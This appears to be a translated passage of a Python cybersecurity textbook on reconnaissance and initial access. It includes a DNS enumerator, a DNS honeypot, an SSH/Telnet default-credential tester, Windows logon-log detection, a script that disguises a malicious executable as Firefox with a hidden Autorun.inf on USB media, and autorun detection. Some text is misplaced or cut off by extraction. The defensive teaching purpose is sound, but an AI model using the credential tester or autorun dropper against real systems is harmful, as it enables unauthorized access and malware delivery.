DNS查询请求DNS服务器提供与特定域名关联的IP地址。为了决定查询哪些域名，DNSExplorer将常用主机列表（列在`dns_search.txt`中）与基础域名（示例中的`google.com`）组合。表1.1显示了默认使用的主机列表。

### 第1章 ■ 实现Pre-ATT&CK目标

表1.1：DNSExplorer默认主机

| www | secure | email |
| --- | --- | --- |
| mail | vpn | cloud |
| remote | dns | owa |
| blog | ftp | admin |
| webmail | test | cdn |
| server | portal | api |
| ns | host | exchange |
| smtp | support | mysql |
| pop | dev | wiki |
| imap | web | cpanel |
| admin | mx | |

读取要搜索的主机列表后，DNSExplorer的主函数调用`SubdomainSearch`。此函数遍历每个主机，并使用`DNSRequest`函数对每个主机执行DNS查询。

如果某些组织拥有多个特定类型的服务器，它们可能会对这些常用主机使用略微不同的名称。例如，拥有多个DNS服务器的组织可能会将它们命名为ns1.example.com、ns2.example.com等。如果`nums`的值为`True`，`HostSearch`函数可以选择性地将数字0-10附加到主机名以识别这些条目。

#### 执行DNS查询

DNSExplorer使用`dns.resolver.Resolver`类中的`resolve`函数执行DNS查询。这在`DNSRequest`函数中通过命令`result = res.resolve(domain)`显示。此命令将返回与该子域名关联的IP地址集合，如果该子域名的记录不存在，则返回`None`值。

DNS查询的结果存储在字典中，字典存储键值对的集合。这个名为`domains`的字典将特定主机（键）映射到与其关联的IP地址（值）。完成后，对发现的每个IP地址调用`ReverseDNS`函数，以查找哪些其他域名与之关联。

#### 反向DNS查询

正向DNS查询将域名转换为IP地址，反向DNS查询则从IP地址转换到与其关联的域名。要执行

##### 运行代码

DNSExploration 可以在不带任何参数的情况下运行。这样做会产生以下示例输出（已截断）：

```
>python DNSExploration.py
www.google.com: ["172.217.13.68"]
iad23s60-in-f4.1e100.net: ["172.217.13.68"]
mail.google.com: ["142.251.33.197"]
iad23s96-in-f5.1e100.net: ["142.251.33.197"]
blog.google.com: ["172.217.7.233"]
iad23s58-in-f9.1e100.net: ["172.217.7.233"]
ns.google.com: ["216.239.32.10"]
ns1.google.com: ["216.239.32.10"]
smtp.google.com: ["209.85.232.26", "209.85.232.27", "209.85.201.26", "209.85.201.27", "209.85.144.26"]
...
```

在示例输出中，我们看到 DNSExploration 成功识别了几个活跃的 Google 主机名，包括 www、mail、blog、ns 和 smtp。对主机名潜在变体的枚举也在 ns1.google.com 中找到了匹配项。

结果还包含来自名为 1e100.net 的域名的多个不同命中项，这证明了该代码能够找到独特的、相关的域名。Google 使用此域名为其所有服务器分配域名，并在多个服务（搜索、Gmail 等）中保持一致性。该域名的由来是因为 1e100 等于一个 googol（古戈尔），这也是公司名称的来源。

### 防御者的 DNS 探索

在上一节中，我们探讨了攻击者如何利用组织的 DNS 基础设施进行侦察。公开可见的 DNS 条目提供了关于不同计算机正在做什么以及它们托管哪些服务的线索。

解决此问题的一种方法是不要在 DNS 条目中放置潜在的敏感信息，只暴露你希望公开可见的系统。另一个选择是主动利用 DNS 进行欺骗。

以下代码清单中的代码文件 `HoneyResolver.py`（也可在本章的下载文件中找到）采用了第二种方法。`HoneyResolver` 的目标是充当一个 DNS 服务器，为真实的子域提供正确的响应，但将其他子域的查询指向一个蜜罐。

```
HoneyResolver.py

from dnslib import *
from dnslib.server import DNSServer

host="localhost"
port = 8053

subdomains = {
    "www.": "10.0.0.1",
    "smtp.": "10.0.0.2"
}
domain = "example.com"
honeyip = "10.0.0.0"

blocked = {}

class HoneyResolver:
    def resolve(self, request, handler):
        subdomain = str(request.q.qname.stripSuffix(domain+"."))
        if subdomain in subdomains:
            reply = request.reply()
            ip = subdomains[subdomain]
            reply.add_answer(RR(
                rname=request.q.qname,
                rtype=QTYPE.A,
                rclass=1,
                ttl=300,
                rdata=A(ip)))
        else:
            reply = request.reply()
            reply.add_answer(RR(
                rname=request.q.qname,
                rtype=QTYPE.A,
                rclass=1,
                ttl=300,
                rdata=A(honeyip)))
        return reply
```

```
resolver = HoneyResolver()
server = DNSServer(resolver, port=port, address=host)
server.start_thread()
while True:
    time.sleep(5)
server.stop()
```

HoneyResolver 使用 Python 的 dnslib 实现了一个简单的 DNS 服务器。dnslib 包含一个 DNSServer 类，该类接受一个 Resolver 类，并将任何 DNS 请求发送给该 Resolver 进行处理。创建服务器后，可以通过调用 `start_thread` 启动它，并且它将一直运行直到调用 `stop`。在这种情况下，循环（其循环条件为 `True`）运行服务器，直到用户终止它。

#### 处理 DNS 请求

HoneyResolver 类处理所有对 DNS 服务器的查询。dnslib 对 Resolver 的唯一要求是它包含一个用于此目的的 `resolve` 函数。全局变量 `subdomains` 定义了域 `example.com` 的几个有效子域。到 `www.example.com` 的流量应路由到 IP 地址 `10.0.0.1`，而到 `smtp.example.com` 的请求应发送到 `10.0.0.2`。对任何其他子域的请求都应发送到蜜罐的 IP 地址 `10.0.0.0`。为了确定请求是否针对有效子域，HoneyResolver 需要查找请求的域名。此值存储在 `request.q.qname` 中，其类型为 `DNSLabel`。对于对 `www.` 子域的请求，它将包含值 `www.example.com.`（注意末尾的句点）。`DNSLabel` 中的 `stripSuffix` 函数允许我们从子域末尾移除 `example.com.`。这将 `www.example.com.` 转换为 `www`，这是存储在 `subdomains` 中的值。使用 `in` 将结果与字典 `subdomains` 的键进行比较，可以确定请求是否针对有效子域。

#### 构建 DNS 响应

对有效子域的请求的响应与定向到蜜罐的响应之间的唯一区别是返回给客户端的 IP 地址。对于对有效域的请求，此 IP 地址可以在 `subdomains` 中查找。对于蜜罐域，所有请求都使用相同的 IP 地址。

```
reply = request.reply()
ip = subdomains[subdomain]
reply.add_answer(RR(
    rname=request.q.qname,
    rtype=QTYPE.A,
    rclass=1,
    ttl=300,
    rdata=A(ip)))
```

前面的代码片段显示了构建对有效子域请求的回复的过程。Resolver 接收到的请求是 `DNSRecord` 的一个实例。`DNSRecord` 类包含一个 `reply` 函数，用于构建一个骨架响应。

有了这个骨架，我们只需要添加客户端正在寻找的答案。`add_answer` 函数接受一个 `RR` 类的实例作为输入。在这个 `RR` 实例中，我们定义了以下内容：

- **rname**：请求的子域名。
- **rtype**：正在发送的 DNS 记录类型。在这种情况下，我们只发送 A 记录。
- **rclass**：值为 1 表示此响应在 Internet 命名空间内。
- **ttl**：TTL 定义了响应应被缓存多长时间。300 秒是五分钟。
- **rdata**：包含请求的 IP 地址。在这种情况下，它被包装在 A 记录中。

响应构建完成后，它被返回给服务器，服务器将其发送给客户端。

##### 运行代码

在前面的示例中，我们使用 Google DNS 服务器进行查找。现在，我们需要配置 DNSExploration 以使用 HoneyResolver 作为其 DNS 服务器。

```
res.nameservers = ["127.0.0.1"]
res.port = 8053
domain = "example.com"
nums = False
```

前面的代码片段显示了对 DNSExploration 代码的必要修改，假设两个脚本都在同一台机器上运行。DNS 解析器使用的名称服务器应设置为环回地址（`127.0.0.1`），端口应更改为 HoneyResolver 使用的端口（`8053`）。此外，域应设置为 `example.com`，`nums` 应设置为 `False` 以禁用子域搜索。

进行这些更改后，启动 HoneyResolver，然后在同一台机器上的另一个终端中执行 DNSExploration。这应该产生以下结果：

```
>python DNSExploration.py
www.example.com: ['10.0.0.1']
mail.example.com: ['10.0.0.0']
remote.example.com: ['10.0.0.0']
blog.example.com: ['10.0.0.0']
webmail.example.com: ['10.0.0.0']
server.example.com: ['10.0.0.0']
ns.example.com: ['10.0.0.0']
smtp.example.com: ['10.0.0.2']
pop.example.com: ['10.0.0.0']
imap.example.com: ['10.0.0.0']
admin.example.com: ['10.0.0.0']
secure.example.com: ['10.0.0.0']
...
```

HoneyResolver 被配置为将 `www.` 和 `smtp.` 子域分别解析为 `10.0.0.1` 和 `10.0.0.2`。所有其他子域都应重定向到 `10.0.0.0` 的蜜罐，如前所述。

## 总结

MITRE ATT&CK 框架的 Pre-ATT&CK 部分描述了攻击者在网络攻击生命周期的准备阶段可以采取的行动。这包括侦察和资源开发。本章深入探讨了侦察战术中的主动扫描和搜索开放技术数据库技术。主动扫描的代码示例展示了一个端口扫描器和旨在击败它的代码，而搜索开放技术数据库的代码则利用 DNS 基础设施进行侦察和欺骗。

## 建议练习

1. `PortScan.py` 中的 `SYNScan` 函数目前仅根据端口是否返回 SYN/ACK 数据包来检查端口是否开放。修改代码以区分关闭的端口（返回 RST）和被防火墙过滤的端口（不返回任何内容）。
2. 目前，`PortScan.py` 实现了 SYN 和 DNS 扫描。修改它以包含其他类型的扫描，例如 ACK 和 XMAS 扫描。

## 第2章
获取初始访问权限

在第1章“实现预ATT&CK目标”中，我们讨论了攻击者如何进行侦察并开发执行攻击所需的资源。在规划攻击并部署这些资源后，下一个合乎逻辑的步骤是尝试获取对目标环境的访问权限。

这一目标在MITRE ATT&CK框架的“初始访问”战术中有所描述。如图2.1所示，该战术包含九种技术，详细说明了攻击者实现初始访问的各种方式。

![](img/975d8ca5deab1803e374b8e58d3ffddc_40_0.png)

在本章中，我们将重点关注其中的两种技术：有效账户和通过可移动介质复制。示例Python代码将演示如何使用Python来设置或执行这些攻击，以及防御者如何使用Python来防御它们。

本章的代码示例存档可在 https://www.wiley.com/go/pythonforcybersecurity 找到，包含以下示例代码文件：

- TestDefaultCredentials.py
- ValidAccountDetection.py
- AutorunSetup.py
- AutorunDetection.py

### 有效账户

初始访问战术中的“有效账户”技术利用了用户账户和机器账户必须存在于目标系统上的事实。如果攻击者能够猜测或以其他方式获知这些账户的凭据，他们就可以通过以合法用户身份进行身份验证来轻松访问系统。

在本节中，我们将假设攻击者了解目标系统上的一组默认账户。这并非一个不合理的假设，因为大多数操作系统或设备制造商都会在其系统中包含某些账户。例如，Windows机器可能有一个管理员账户，Linux包含一个root账户，而物联网设备制造商可能会在其设备中嵌入特定于供应商的账户。

如果用户没有——或者无法——禁用或更改这些账户的密码，简单的Google搜索就可以揭示设备的默认凭据，并允许访问这些设备。这种攻击技术正是Mirai僵尸网络及其许多后代能够访问数以万计易受攻击设备的原因。

#### 发现默认账户

对有效账户和默认账户的测试最好通过网络进行。几种不同的协议允许远程访问计算机，包括RDP、SSH和Telnet。FTP、SMTP和许多网站需要用户身份验证才能访问受保护的功能。使用这些系统的身份验证门户，攻击者可以测试一组凭据是否对特定设备有效。

```
TestDefaultCredentials.py
import paramiko
import telnetlib
import socket
```

```
def SSHLogin(host,port,username,password):
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(host,port=port,username=username,password=password)
        ssh_session = ssh.get_transport().open_session()
        if ssh_session.active:
            print("SSH login successful on %s:%s with username %s and password %s" % (host,port,username,password))
        ssh.close()
    except:
        print("SSH login failed %s %s" % (username,password))

def TelnetLogin(host,port,username,password):
    tn = telnetlib.Telnet(host,port,timeout=1)
    tn.read_until(b"login: ")
    tn.write((username + "\n").encode("utf-8"))
    tn.read_until(b"Password: ")
    tn.write((password + "\n").encode("utf-8"))
    try:
        result = tn.expect([b"Last login"])
        if (result[0] > 0):
            print("Telnet login successful on %s:%s with username %s and password %s" % (host,port,username,password))
        tn.close()
    except (EOFError,socket.timeout):
        print("Telnet login failed %s %s" % (username,password))

host = "127.0.0.1"
sshport = 2200
telnetport = 23
with open("defaults.txt","r") as f:
    for line in f:
        vals = line.split()
        username = vals[0].strip()
        password = vals[1].strip()
        SSHLogin(host,sshport,username,password)
        TelnetLogin(host,telnetport,username,password)
```

代码示例 `TestDefaultCredentials.py` 演示了攻击者如何使用远程访问协议来测试潜在的账户凭据。此代码示例尝试使用SSH和Telnet协议对目标系统进行身份验证。

#### 访问默认凭据列表

`TestDefaultCredentials` 的目标是确定目标系统上的账户是否使用了常见凭据。我们测试的凭据对是从Python代码 `main` 部分中一个名为 `defaults.txt` 的文件中读取的，如下代码片段所示：

```
with open("defaults.txt", "r") as f:
    for line in f:
        vals = line.split()
        username = vals[0].strip()
        password = vals[1].strip()
```

在此代码片段中，我们通过调用 `open()` 函数打开一个指向 `defaults.txt` 的只读句柄，并将其命名为 `f`。这使我们能够在 `for` 循环中遍历文件的每一行。

此文件中的凭据格式为“用户名 密码”。在 `for` 循环中调用 `split()` 使用空格作为分隔符将用户名和密码分开。在调用 `strip()` 移除任何不必要的空白后，结果存储在 `username` 和 `password` 变量中。

#### 在Python中启动SSH连接

SSH代表**安全外壳**，是一种加密客户端和服务器之间所有通信的协议。用户可以使用用户名和密码，或使用服务器信任的RSA密钥对向SSH服务器进行身份验证。

在此示例中，我们将使用 `paramiko` 库来处理SSH连接的机制。在 `SSHLogin` 函数中调用 `paramiko.SSHClient()` 会设置一个SSH客户端实例。下一行代码表示，如果服务器的公钥不被我们的计算机信任，则应自动将其添加到受信任密钥列表中。

接下来，在我们的 `SSHClient` 实例中调用 `connect` 函数，允许我们测试一组潜在的凭据。创建会话（称为 `ssh_session`）后，我们可以测试是否猜对了正确的凭据集。

运行此函数时，我们可能会遇到三种情况之一。如果我们拥有正确的凭据，我们应该能够成功登录。如果不正确，登录应该失败。然而，也有可能发生错误导致测试无效（例如互联网连接丢失）。

前两种情况通过检查SSH会话的 `active` 变量的值来处理。如果会话处于活动状态，说明我们识别出了正确的凭据并相应地打印结果。如果会话不处于活动状态，则凭据不正确，不打印任何内容。

`except` 块处理最后一种情况，即发生错误且测试无效。在这种情况下，代码会打印出该特定用户名和密码的登录尝试失败。这使得可以对该凭据集进行后续测试，以尝试确定它们是否有效。

#### 在Python中执行Telnet查询

SSH协议旨在取代不安全的Telnet协议。两者执行相同的工作，但SSH提供比Telnet更强的身份验证和数据保护。然而，尽管存在安全问题，Telnet仍被一些系统使用，例如物联网设备。

图2.2显示了Wireshark中Telnet身份验证流的一个片段。虽然某些数据包的内容不可打印，但身份验证信息清晰可见。Telnet协议使用 `login:` 提示输入用户名，然后使用 `Password:` 请求密码。

![](img/975d8ca5deab1803e374b8e58d3ffddc_44_0.png)

这些提示使得使用Python的 `telnetlib` 库实现Telnet客户端变得容易。设置Telnet客户端实例后，我们可以使用 `read_until()` 函数读取服务器发送的数据，直到收到特定的响应。在第一个提示（`login:`）处，我们提供用户名；在第二个提示（`Password:`）处，我们输入密码。

此时，我们可能拥有一个有效的Telnet会话，但我们需要检查。为此，我们可以利用Telnet服务器的另一个常见特性。如图2.2所示，许多服务器会说明上次成功登录的时间（假设之前发生过Telnet登录）。`expect` 函数允许我们从服务器消费数据，直到看到短语 `Last login`。`expect` 函数返回该短语在服务器发送的数据中的索引，因此非负结果意味着我们找到了它。如果是这种情况，我们打印成功消息。否则，凭据不正确，连接将在一秒后超时，并打印失败消息。

与SSH客户端一样，也有可能出现问题。例如，我们可能正在尝试连接到一个使用 `user:` 而不是 `login:` 来提示输入用户名的Telnet服务器。如果是这种情况，我们对 `read_until()` 的调用将永远不会触发。

如果是这种情况，我们将读取到服务器发送的数据末尾并继续寻找更多数据，从而触发超时或文件结束（EOF）异常。在这种情况下，`TelnetLogin` 函数将打印一个类似于 `SSHLogin` 的错误，表明需要进一步测试。

---

3.  修改 `DNSExploration.py`，按IP地址而不是域名对结果进行分组。这有助于识别组织内具有多种功能的系统。

4.  目前，`HoneyResolver.py` 使得区分真实和虚假结果变得容易，因为所有虚假结果都解析为相同的IP地址。修改代码，仅为某些虚假子域名分配唯一的IP地址进行解析。

5.  `HoneyResolver.py` 仅发送包含A记录的响应，这对于某些请求是不合适的。扩展代码，为每个请求发送正确类型的记录。

##### 运行代码

`TestDefaultCredentials` 旨在确定 SSH 或 Telnet 服务器是否允许使用一组默认凭据进行身份验证。要使代码成功运行，必须运行这些服务器。这在 Linux 系统上最容易实现，因为可以通过包管理器安装并启用 SSH 和 Telnet。

在运行 SSH 和 Telnet 服务器的系统上，如果存在一个用户账户，其凭据包含在 `defaults.txt` 中，那么运行 `TestDefaultCredentials` 将产生类似以下的输出：

```
>python TestDefaultCredentials.py
SSH login successful on 127.0.0.1:22 with username user1 and password Password!!123
Telnet login successful on 127.0.0.1:23 with username user1 and password Password!!123
```

如图所示，代码将打印出任何成功登录的凭据。在这个例子中，凭据 `user1` 和 `Password!!123` 被 SSH 和 Telnet 服务器都接受了。

### 防御者的账户监控

前面的示例演示了如何使用 Python 通过远程登录服务来测试默认凭据或已被泄露的凭据的使用情况。在本节中，我们将探讨防御者如何使用 Python 检测 Windows 登录尝试。

```python
ValidAccountDetection.py
import win32evtlog

server = "localhost"
logtype = "Security"
flags = win32evtlog.EVENTLOG_FORWARDS_READ|win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID):
    logs = []
    h = win32evtlog.OpenEventLog(server,logtype)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def DetectBruteForce():
    failures = {}
    events = QueryEventLog(4625)
    for event in events:
        if event.StringInserts[0].startswith("S-1-5-21"):
            account = event.StringInserts[1]
            if account in failures:
                failures[account] += 1
            else:
                failures[account] = 1
    for account in failures:
        print("%s: %s failed logins" % (account, failures[account]))

def CheckDefaultAccounts():
    with open("defaults.txt", "r") as f:
        defaults = [[x for x in line.split(' ')][0] for line in f]
    with open("allowlist.txt", "r") as f:
        allowed = f.read().splitlines()

    events = QueryEventLog(4624)
    for event in events:
        if event.StringInserts[8] == ["10", "3"]:
            if event.StringInserts[5] in defaults:
                if event.StringInserts[18] not in allowed:
                    print("Unauthorized login to %s from %s" %
                          (event.StringInserts[5], event.StringInserts[18]))

DetectBruteForce()
CheckDefaultAccounts()
```

代码示例 `ValidAccountDetection.py` 使用 Windows 事件日志来检测针对特定账户的失败登录尝试。在凭据填充攻击中，攻击者会尝试许多不同的凭据对，这些失败的登录尝试会很常见。

该代码还使用事件日志来测试对默认账户或其他受控访问账户的未授权访问。例如，某个特定账户可能只能从特定的 IP 地址或 IP 地址集合法访问，任何其他登录尝试都会自动被视为可疑。

#### Windows 事件日志简介

Windows 在多个不同的日志文件中记录各种不同的事件。在本例中，我们将重点关注安全日志。可以使用 Windows 操作系统自带的事件查看器访问此日志。

## 第 2 章 ■ 获取初始访问权限

Windows 为每种事件类型分配了代码，并且可以使用这些代码搜索和过滤事件日志。在本练习中，我们主要关注两个事件代码：

- 4624：成功的登录尝试
- 4625：失败的登录尝试

图 2.3 显示了一个成功的登录尝试（代码 4624）的 Windows 事件日志示例。如图所示，此日志条目包含大量关于事件的信息，包括目标用户名（Administrator）、域名等。

![](img/975d8ca5deab1803e374b8e58d3ffddc_47_0.png)

对于此事件，一个值得关注的字段是 *LogonType*。Windows 为不同类型的登录事件分配了不同的代码。表 2.1 列出了登录类型及其含义。

**表 2.1：** Windows 登录类型

| 登录类型 | 登录标题 | 描述 |
| :--- | :--- | :--- |
| 0 | 系统 | 仅由系统账户使用，例如在系统启动时。 |
| 2 | 交互式 | 用户登录到此计算机。 |
| 3 | 网络 | 用户或计算机从网络登录到此计算机。 |
| 4 | 批处理 | 批处理登录类型由批处理服务器使用，进程可能代表用户执行而无需其直接干预。 |
| 5 | 服务 | 服务由服务控制管理器启动。 |
| 7 | 解锁 | 此工作站已解锁。 |
| 8 | 网络明文 | 用户从网络登录到此计算机。用户的密码以其未哈希的形式传递给身份验证包。所有内置身份验证包在通过网络发送凭据之前都会对其进行哈希处理。凭据不会以明文（也称为 cleartext）形式在网络上传输。 |
| 9 | 新凭据 | 调用方克隆了其当前令牌，并为出站连接指定了新凭据。新的登录会话具有相同的本地标识，但对其他网络连接使用不同的凭据。 |
| 10 | 远程交互式 | 用户使用终端服务或远程桌面远程登录到此计算机。 |
| 11 | 缓存交互式 | 用户使用存储在本地计算机上的网络凭据登录到此计算机。未联系域控制器来验证凭据。 |
| 12 | 缓存远程交互式 | 与远程交互式相同。用于内部审计。 |
| 13 | 缓存解锁 | 工作站登录。 |

## 第 2 章 ■ 获取初始访问权限

在本练习中，我们主要关注登录类型 10 `RemoteInteractive` 和登录类型 3 `Network`。这表明有人使用 RDP 或类似方法远程认证到目标设备。
RDP 是凭据填充攻击和横向移动中常用的工具，因为它暴露了一个身份验证门户，并在成功认证后提供对目标系统的深度访问。在寻找对特殊账户的无效访问时，我们将过滤这些登录类型。

#### 在 Python 中访问事件日志

来自 `pywin32` Python 模块的 `win32evtlog` 库使得在 Python 中访问和查看事件日志成为可能。`QueryEventLog` 函数使用此库从安全日志中提取事件数据，供程序中的其他函数进行分析。
要成功查询 Windows 事件日志，我们需要知道一些关键信息，包括以下内容：

- **服务器：** Windows 允许本地或远程访问事件日志。在本例中，我们将使用 `server` 值 `localhost` 查询本地日志。
- **日志类型：** Windows 有几个不同的日志文件。要监控身份验证数据，我们需要 `Security` 日志。
- **标志：** 标志定义了我们希望如何读取日志数据。使用 `EVENTLOG_FORWARDS_READ` 和 `EVENTLOG_SEQUENTIAL_READ`。

有了这些信息，我们就可以调用 `OpenEventLog()` 并开始读取其内容。对 `ReadEventLog()` 的调用被放置在一个无限循环中，因为我们一次只能读取少量记录。当没有剩余条目时（导致 `events` 为 `False`），循环终止。
`QueryEventLog` 的目标是过滤并提取具有特定事件 ID 的条目。`DetectBruteForce` 将使用事件 ID 4625 来查找失败的登录尝试，而 `CheckDefaultAccounts` 则搜索事件 ID 为 4624 的成功登录。

#### 检测失败的登录尝试

调用 `QueryEventLog` 为 `DetectBruteForce` 提供了一个表示失败登录尝试的日志条目列表。下一阶段是确定这些尝试是表示凭据填充尝试，还是用户尝试输入密码时的拼写错误。

为此，`DetectBruteForce` 会统计每个用户账户的失败登录尝试次数。此过程的第一步是识别哪些登录尝试是针对用户账户的，哪些不是。
图 2.4 展示了一个失败登录尝试的示例日志。`EventData` 字段中的值在 Python 中被称为 `StringInserts`。

![](img/975d8ca5deab1803e374b8e58d3ffddc_50_0.png)

**图 2.4：** 失败的登录尝试

我们需要确定该登录尝试是针对哪个用户账户的。此值存储在 `TargetUserName` 中，它是第六个 `EventData` 字段或 `StringInserts[5]`。代码使用一个以用户名为索引的 Python 字典来存储失败登录的计数。如果某个事件记录是针对某个账户的首次失败登录实例，则会创建一个新的字典条目。否则，相应字典条目中的值会递增。
在函数结束时，会打印出每个用户的失败登录尝试次数。基于此值，管理员可以判断针对给定账户的失败登录尝试是攻击的迹象，还是可以归因于简单的错误。

#### 识别对默认账户的未授权访问

除了检测尝试的凭证填充攻击外，`ValidAccountDetection` 还会查找对某些账户的未授权访问。访问尝试的有效性是基于 IP 地址允许列表来确定的。
在加载默认账户列表和允许列表，并查询事件日志中事件 ID 4624 之后，`CheckDefaultAccounts` 会对这些日志条目执行一系列检查，包括以下内容：

- **StringInserts[8]**：此值存储登录类型值。检查值为 3 和 10 是在查找“网络”或“远程交互”会话，例如通过 RDP 的登录尝试。
- **StringInserts[5]**：此值存储用户名。代码会检查此用户名是否在默认/受限账户列表中。
- **StringInserts[18]**：此值存储发起登录尝试的 IP 地址。如果此值不在允许列表中，则该登录尝试是未授权的。

如果某个特定的日志条目通过了所有这三项检查，那么它就是对受保护账户的未授权登录。在这种情况下，代码会向用户报告此事实。

##### 运行代码

既然我们已经了解了 `ValidAccountDetection` 的功能，现在运行它以产生类似以下的输出。由于访问 Windows 事件日志所需的权限，此代码必须在管理员命令提示符下运行。

```
>python ValidAccountDetection.py
-: 3 failed logins
testuser: 2 failed logins
Unauthorized login to Administrator from 97.126.53.119
```

前面的输出展示了 `ValidAccountDetection` 的两个功能。前几行显示了系统上某些账户的失败登录尝试。这里的数字较低，意味着计算机不太可能遭受凭证填充攻击。

输出的最后一行列出了尝试对计算机进行未授权访问的情况。在本例中，我们看到有人从一个不在允许列表中的 IP 地址访问了 Administrator 账户。这表明需要进一步调查并为受影响的系统实施更好的访问控制。

### 通过可移动介质复制

利用有效的用户账户使攻击者能够通过网络访问目标系统。虽然这种攻击向量有效且被广泛使用，但它也可能容易被基于网络的安全解决方案检测和阻止。

另一种获取初始访问权限的方法是使用可移动介质，如 USB 驱动器、CD/DVD 等。当用户将可移动介质插入驱动器时，介质上的恶意内容可能会在其计算机上运行。

#### 利用自动运行

过去，Windows 操作系统默认启用自动运行。这使得在这些设备上分发的软件更加用户友好，因为当驱动器插入计算机时，主应用程序会自动运行。

然而，同样的功能也可能被滥用，通过可移动介质传播恶意软件。因此，Windows 操作系统默认禁用自动运行。

对于运行旧版操作系统或用户决定启用自动运行的计算机，自动运行是一个可行的感染向量。在自动运行被禁用的情况下，一个足够诱人的文件名可能会诱使用户自己执行恶意软件。

```
AutorunSetup.py
import PyInstaller.__main__
import shutil
import os

filename = "malicious.py"
exename = "benign.exe"
icon = "Firefox.ico"
pwd = "X:"
usbdir = os.path.join(pwd, "USB")

if os.path.isfile(exename):
    os.remove(exename)

# Create executable from Python script
PyInstaller.__main__.run([
    "malicious.py",
    "--onefile",
    "--clean",
    "--log-level=ERROR",
    "--name="+exename,
    "--icon="+icon
])

# Clean up after Pyinstaller
shutil.move(os.path.join(pwd,"dist",exename),pwd)
shutil.rmtree("dist")
shutil.rmtree("build")
shutil.rmtree("__pycache__")
os.remove(exename+".spec")

# Create Autorun File
with open("Autorun.inf","w") as o:
    o.write("(Autorun)\n")
    o.write("Open="+exename+"\n")
    o.write("Action=Start Firefox Portable\n")
    o.write("Label=My USB\n")
    o.write("Icon="+exename+"\n")

# Move files to USB and set to hidden
shutil.move(exename,usbdir)
shutil.move("Autorun.inf",usbdir)
os.system("attrib +h ""+os.path.join(usbdir,"Autorun.inf")+""")
```

示例代码 `AutorunSetup.py` 使用 Python 从 Python 脚本创建一个恶意可执行文件，并为其生成一个自动运行文件。然后将这些文件移动到指定的 USB 目录。

#### 将 Python 脚本转换为 Windows 可执行文件

Python 是一种解释型语言，这意味着 Python 代码需要解释器才能执行。虽然 Python 是一种常用语言，但它并未随 Windows 默认分发，因此我们不能假设目标系统已安装它。

Python 的 `pyinstaller` 包解决了这个问题。它允许将 Python 脚本打包为 Windows 可移植可执行文件。这包括在文件中包含代码副本及其所有所需的库，使其能够在任何 Windows 系统上运行。

AutorunSetup 使用 pyinstaller 将恶意 Python 脚本转换为可执行文件。这是通过调用 `PyInstaller.__main__.run` 并传递以下参数来实现的：

- **malicious.py**：这是要转换为可执行文件的 Python 源文件。
- **--onefile**：这指定输出应为一个单独的、自包含的可执行文件。
- **--clean**：这会在构建可执行文件之前清除 pyinstaller 的缓存并删除临时文件。
- **--log-level=ERROR**：这表示在 pyinstaller 运行时，只有错误级别的日志消息应打印到终端。
- **--name=exename**：这指定生成的可执行文件的名称应设置为 exename 中的值（benign.exe）。
- **--icon=icon**：这设置生成的可执行文件的显示图标（Mozilla Firefox 标志）。

运行此代码会生成一个自包含的可执行文件，该文件运行关联 Python 文件中的代码。此可执行文件可用作自动运行脚本的目标或用于社会工程攻击。通过使可执行文件看起来像值得信赖的东西（如 Mozilla Firefox），攻击者可以增加用户点击并运行代码的机会。

#### 生成自动运行文件

Windows 自动运行使用名为 Autorun.inf 的文件来定义自动运行程序应执行的操作。此文件具有类似以下示例的固定格式：

```
(Autorun)
Open=benign.exe
Action=Start Firefox Portable
Label=My USB
Icon=benign.exe
```

前面的文件指定当 USB 驱动器插入计算机时应自动运行 benign.exe，并且自动播放对话框应显示“Start Firefox Portable”。在 Windows 资源管理器中，USB 驱动器应标记为“My USB”，并应使用 benign.exe 中的图标，而不是标准的驱动器图标。

AutorunSetup 使用以下代码片段创建此 Autorun.inf 文件：

```
with open("Autorun.inf", "w") as o:
    o.write("(Autorun)\n")
    o.write("Open="+exename+"\n")
```

#### 设置可移动媒体

创建 `Autorun.inf` 文件后，剩下的工作就是将其和生成的可执行文件放置到恶意可移动驱动器上。代码使用 `shutil.move` 将这些文件移动到 `usbdir` 指定的驱动器位置。

程序还采取了额外步骤，通过命令 `os.system("attrib +h ""+os.path.join(usbdir,"Autorun.inf")+""")` 来隐藏 `Autorun.inf` 文件。`os.system()` 函数允许在 Windows 命令提示符下执行代码。此代码使用 `attrib +h` 命令来隐藏 `Autorun.inf` 文件。

隐藏 `Autorun.inf` 文件的原因是，众所周知，自动运行功能不安全，可能被滥用。如果计算机上禁用了自动运行功能，用户如果没有看到旨在自动运行它的 `Autorun.inf` 文件，可能会更倾向于点击恶意可执行文件。

##### 运行代码

现在，尝试运行 `AutorunSetup.py`。运行时，请将 `usbdir` 更改为系统上存在的目录。

如果成功，此命令将不会产生任何输出。但是，在 `usbdir` 指示的位置，你应该会看到类似图 2.5 的内容。

![](img/975d8ca5deab1803e374b8e58d3ffddc_55_0.png)

此图显示了带有 Firefox 图标的可执行文件 `benign.exe`。此外，`Autorun.inf` 图标是半透明的，表明它是隐藏的，仅因为 Windows 资源管理器设置为显示隐藏文件才可见。

### 检测自动运行脚本

上一节使用了 Windows 自动运行功能将恶意软件传递到目标计算机。如果此计算机上启用了自动运行功能——或者用户执行了恶意文件——那么攻击者就获得了对目标系统的访问权限和代码执行权限。

## AutorunDetection.py

```python
import win32con
from win32api import GetLogicalDriveStrings
from win32file import GetDriveType
import os.path
import psutil

def GetRemovableDrives():
    driveStrings = GetLogicalDriveStrings()
    drives = [item for item in driveStrings.split("\x00") if item]
    return [drive for drive in drives if GetDriveType(drive) is
win32con.DRIVE_REMOVABLE]

def CheckAutorun(drive):
    filename = drive+"Autorun.inf"
    if os.path.isfile(filename):
        print("Autorun file at %s" % filename)
        with open(filename,"r") as f:
            for line in f:
                if line.startswith("Open"):
                    ind = line.index("=")
                    return line[ind+1:].rstrip()
    else:
        return None

def DetectAutorunProcess(executable):
    for proc in psutil.process_iter():
        if executable == proc.name():
            print("Autorun file running with PID %d" % proc.pid)

for drive in GetRemovableDrives():
    executable = CheckAutorun(drive)
    if executable:
        DetectAutorunProcess(executable)
```

代码文件 `AutorunDetection.py` 旨在帮助防御者识别和应对系统上的自动运行威胁。此代码确定可移动驱动器是否包含 `Autorun.inf` 文件，如果包含，则检查其指向的可执行文件是否在系统上运行。

#### 识别可移动驱动器

